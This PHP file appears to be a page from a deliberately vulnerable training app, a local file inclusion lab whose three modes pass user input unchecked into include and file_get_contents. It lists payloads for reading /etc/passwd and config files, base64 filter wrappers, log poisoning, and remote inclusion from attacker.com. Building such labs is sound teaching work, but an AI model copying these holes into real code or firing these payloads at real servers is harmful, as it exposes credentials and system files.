<?php
// DVPS - LFI Lab
$vuln = $_GET['vuln'] ?? 'basic';
$page = $_GET['page'] ?? 'home';

$content = '';
$error = '';

switch($vuln) {
    case 'basic':
        // Basic LFI
        $file_path = 'pages/' . $page . '.php';
        if (file_exists($file_path)) {
            ob_start();
            include($file_path);
            $content = ob_get_clean();
        } else {
            $error = "Page not found!";
        }
        break;

    case 'filtered':
        // With basic filter
        if (strpos($page, '..') !== false || strpos($page, '/') !== false) {
            $error = "Invalid page name!";
        } else {
            $file_path = 'pages/' . $page . '.php';
            if (file_exists($file_path)) {
                ob_start();
                include($file_path);
                $content = ob_get_clean();
            } else {
                $error = "Page not found!";
            }
        }
        break;

    case 'wrapper':
        // PHP wrapper
        $file_path = $page;
        if (file_exists($file_path)) {
            $content = file_get_contents($file_path);
        } else {
            // Try PHP filters
            $content = @file_get_contents($page);
            if (!$content) {
                $error = "File not found!";
            }
        }
        break;
}

// Create sample pages
if (!is_dir('pages')) {
    mkdir('pages', 0777, true);
    file_put_contents('pages/home.php', '<h3>Welcome to Home Page</h3>');
    file_put_contents('pages/about.php', '<h3>About Us</h3><p>Company information...</p>');
    file_put_contents('pages/contact.php', '<h3>Contact Page</h3>');
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>LFI Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>📄 LFI Lab</h1>
        <a href="../index.php">← Back to File Security Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> LFI</h3>
            <p>Try these payloads:</p>
            <ul>
                <li><strong>Basic:</strong> ../../../../etc/passwd</li>
                <li><strong>PHP Wrapper:</strong> php://filter/convert.base64-encode/resource=index.php</li>
                <li><strong>Log Poisoning:</strong> ../../var/log/apache2/access.log</li>
                <li><strong>RFI:</strong> http://attacker.com/shell.txt</li>
            </ul>
        </div>

        <div>
            <a href="?vuln=basic">Basic LFI</a> |
            <a href="?vuln=filtered">With Filter</a> |
            <a href="?vuln=wrapper">PHP Wrappers</a>
        </div>

        <form method="GET">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            Page to load: <input type="text" name="page" value="<?= htmlspecialchars($page) ?>" style="width: 100%;">
            <button type="submit">Load Page</button>
        </form>

        <?php if ($error): ?>
            <div class="error"><?= $error ?></div>
        <?php endif; ?>

        <?php if ($content): ?>
            <div class="result">
                <strong>Page Content:</strong><br>
                <?= $content ?>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Available Pages:</h4>
            <ul>
                <li>home</li>
                <li>about</li>
                <li>contact</li>
                <li>Try: ../../config/database.php</li>
                <li>Try: php://filter/convert.base64-encode/resource=index.php</li>
            </ul>
        </div>
    </div>
</body>
</html>
